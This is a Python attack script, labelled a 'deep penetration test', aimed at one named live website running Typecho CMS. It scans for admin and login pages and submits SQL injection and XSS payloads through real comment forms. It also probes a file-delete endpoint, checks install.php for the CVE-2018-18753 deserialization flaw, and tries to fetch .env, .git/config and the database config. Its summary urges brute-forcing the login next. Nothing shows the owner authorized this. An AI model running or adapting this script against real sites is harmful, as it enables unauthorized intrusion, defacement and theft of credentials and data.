# -*- coding: utf-8 -*-
"""
Typecho CMS 深度测试
测试：文件上传、下载、评论、已知漏洞
"""

import requests
import re
from urllib.parse import urljoin

target = "http://51cg1.com"
session = requests.Session()

print("="*80)
print("🔍 TYPECHO CMS DEEP PENETRATION TEST")
print("="*80)
print(f"Target: {target}")
print()

# ============================================================================
# 1. Typecho版本识别
# ============================================================================
print("[1] Typecho Version Detection")
print("-"*80)

version_paths = [
    '/install.php',
    '/install/index.php',
    '/admin/',
    '/admin/login.php',
    '/usr/themes/default/footer.php',
    '/var/Typecho/Common.php',
]

for path in version_paths:
    try:
        url = urljoin(target, path)
        response = session.get(url, timeout=5)
        
        if response.status_code == 200:
            print(f"✅ {path}: {response.status_code}")
            
            # 查找版本信息
            version_patterns = [
                r'Typecho\s+([\d.]+)',
                r'version["\']?\s*[:=]\s*["\']?([\d.]+)',
                r'Typecho/(\d+\.\d+)',
            ]
            
            for pattern in version_patterns:
                match = re.search(pattern, response.text, re.IGNORECASE)
                if match:
                    print(f"   🔥 Found version: {match.group(1)}")
                    break
            
            # 保存页面用于分析
            if 'install' in path or 'admin' in path:
                with open(f"typecho_{path.replace('/', '_')}.html", "w", encoding="utf-8") as f:
                    f.write(response.text[:5000])
        
        elif response.status_code == 301 or response.status_code == 302:
            print(f"⚠️ {path}: {response.status_code} -> {response.headers.get('Location', 'Unknown')}")
        
    except Exception as e:
        pass

# ============================================================================
# 2. 寻找后台登录页面
# ============================================================================
print("\n[2] Finding Admin Panel")
print("-"*80)

admin_paths = [
    '/admin',
    '/admin/',
    '/admin/login.php',
    '/admin/index.php',
    '/admin.php',
    '/login.php',
    '/wp-admin',  # 有时会混用
    '/backend',
    '/manage',
]

for path in admin_paths:
    try:
        url = urljoin(target, path)
        response = session.get(url, timeout=5, allow_redirects=False)
        
        if response.status_code == 200:
            print(f"✅ Found: {path}")
            
            # 检查是否是登录页面
            if any(keyword in response.text.lower() for keyword in ['login', 'password', 'username', '登录', '密码']):
                print(f"   🔥 This is a login page!")
                
                # 保存登录页面
                with open("typecho_login_page.html", "w", encoding="utf-8") as f:
                    f.write(response.text)
                
                # 分析表单
                forms = re.findall(r'<form[^>]*>(.*?)</form>', response.text, re.DOTALL | re.IGNORECASE)
                if forms:
                    print(f"   Found {len(forms)} form(s)")
        
        elif response.status_code in [301, 302]:
            location = response.headers.get('Location', '')
            print(f"⚠️ {path}: Redirect to {location}")
    
    except Exception as e:
        pass

# ============================================================================
# 3. 测试评论功能
# ============================================================================
print("\n[3] Testing Comment Function")
print("-"*80)

# 首先找到一篇文章
try:
    response = session.get(target, timeout=5)
    
    # 查找文章链接
    article_links = re.findall(r'href=["\']([^"\']*(?:archives|post|article)[^"\']*)["\']', response.text, re.IGNORECASE)
    
    if article_links:
        article_url = urljoin(target, article_links[0])
        print(f"✅ Found article: {article_url}")
        
        # 访问文章页面
        response = session.get(article_url, timeout=5)
        
        if response.status_code == 200:
            # 查找评论表单
            if 'comment' in response.text.lower():
                print(f"   ✅ Article has comment section")
                
                # 查找评论提交的action
                comment_action = re.search(r'<form[^>]*action=["\']([^"\']*comment[^"\']*)["\']', response.text, re.IGNORECASE)
                if comment_action:
                    comment_url = urljoin(article_url, comment_action.group(1))
                    print(f"   Comment action: {comment_url}")
                    
                    # 测试SQL注入
                    print(f"\n   [Test 1] SQL Injection in comment...")
                    sql_payloads = [
                        "' OR '1'='1",
                        "1' OR '1'='1' --",
                        "admin'--",
                        "' UNION SELECT NULL--",
                    ]
                    
                    for payload in sql_payloads:
                        try:
                            data = {
                                'author': payload,
                                'mail': 'test@test.com',
                                'text': 'test comment',
                            }
                            
                            response = session.post(comment_url, data=data, timeout=5)
                            
                            # 检查是否有SQL错误
                            if any(err in response.text.lower() for err in ['sql', 'mysql', 'syntax', 'error', 'warning']):
                                print(f"      🔥 Possible SQL injection: {payload}")
                                print(f"      Response: {response.text[:200]}")
                        except:
                            pass
                    
                    # 测试XSS
                    print(f"\n   [Test 2] XSS in comment...")
                    xss_payloads = [
                        '<script>alert(1)</script>',
                        '<img src=x onerror=alert(1)>',
                        '<svg onload=alert(1)>',
                    ]
                    
                    for payload in xss_payloads:
                        try:
                            data = {
                                'author': 'test',
                                'mail': 'test@test.com',
                                'text': payload,
                            }
                            
                            response = session.post(comment_url, data=data, timeout=5)
                            
                            # 检查payload是否被过滤
                            if payload in response.text:
                                print(f"      🔥 Possible XSS: {payload}")
                            else:
                                print(f"      ✅ Filtered: {payload}")
                        except:
                            pass
            else:
                print(f"   ❌ No comment section found")
    else:
        print(f"❌ No article links found")

except Exception as e:
    print(f"❌ Error: {e}")

# ============================================================================
# 4. 测试文件上传功能
# ============================================================================
print("\n[4] Testing File Upload")
print("-"*80)

upload_paths = [
    '/admin/write-post.php',
    '/admin/upload.php',
    '/admin/media.php',
    '/action/upload',
    '/index.php/action/upload',
]

for path in upload_paths:
    try:
        url = urljoin(target, path)
        response = session.get(url, timeout=5)
        
        if response.status_code == 200:
            print(f"✅ {path}: Accessible")
            
            if 'upload' in response.text.lower():
                print(f"   🔥 May have upload functionality")
        
        elif response.status_code == 403:
            print(f"⚠️ {path}: Forbidden (需要登录)")
        
        elif response.status_code in [301, 302]:
            print(f"⚠️ {path}: Redirect")
    
    except Exception as e:
        pass

# ============================================================================
# 5. 测试已知Typecho漏洞
# ============================================================================
print("\n[5] Testing Known Typecho Vulnerabilities")
print("-"*80)

# CVE-2018-18753: Typecho反序列化漏洞
print("\n[CVE-2018-18753] Typecho Deserialization RCE")
try:
    # 这个漏洞在install.php
    install_url = urljoin(target, '/install.php')
    response = session.get(install_url, timeout=5)
    
    if response.status_code == 200:
        print(f"   ✅ install.php is accessible")
        print(f"   ⚠️ May be vulnerable to CVE-2018-18753")
        print(f"   Exploit: Requires crafted cookie with serialized payload")
    else:
        print(f"   ❌ install.php not accessible")

except Exception as e:
    print(f"   Error: {e}")

# 任意文件删除漏洞
print("\n[Arbitrary File Delete] Testing...")
try:
    # 某些版本的Typecho存在任意文件删除
    delete_url = urljoin(target, '/admin/file.php?delete=1')
    response = session.get(delete_url, timeout=5)
    
    if response.status_code != 404:
        print(f"   ⚠️ file.php may be accessible")
    else:
        print(f"   ✅ file.php not found")

except Exception as e:
    pass

# SQL注入漏洞测试
print("\n[SQL Injection] Testing common injection points...")
sql_test_urls = [
    '/index.php?cid=1\'',
    '/index.php?p=1\'',
    '/archives/1\'',
]

for test_url in sql_test_urls:
    try:
        url = urljoin(target, test_url)
        response = session.get(url, timeout=5)
        
        # 检查SQL错误
        if any(err in response.text.lower() for err in ['sql', 'mysql', 'syntax error', 'warning']):
            print(f"   🔥 Possible SQL injection: {test_url}")
            print(f"   Response: {response.text[:200]}")
    except:
        pass

# ============================================================================
# 6. 信息泄露测试
# ============================================================================
print("\n[6] Information Disclosure")
print("-"*80)

info_paths = [
    '/config.inc.php',
    '/.git/config',
    '/.env',
    '/phpinfo.php',
    '/info.php',
    '/.htaccess',
    '/robots.txt',
    '/sitemap.xml',
]

for path in info_paths:
    try:
        url = urljoin(target, path)
        response = session.get(url, timeout=5)
        
        if response.status_code == 200 and len(response.text) > 0:
            print(f"✅ {path}: Accessible ({len(response.text)} bytes)")
            
            # 检查是否包含敏感信息
            if any(keyword in response.text.lower() for keyword in ['password', 'database', 'mysql', 'root']):
                print(f"   🔥 May contain sensitive information!")
        
        elif response.status_code == 301:
            print(f"⚠️ {path}: Redirected")
    
    except Exception as e:
        pass

print("\n" + "="*80)
print("📊 TEST SUMMARY")
print("="*80)
print("""
测试完成！检查以下文件获取详细信息：
- typecho_*.html - 保存的页面
- typecho_login_page.html - 登录页面（如果找到）

发现的问题将在上面显示。

下一步建议：
1. 如果找到登录页面，尝试暴力破解
2. 如果找到评论功能，深入测试SQL注入和XSS
3. 如果install.php可访问，尝试CVE-2018-18753
4. 继续寻找文件上传点
""")
print("="*80)
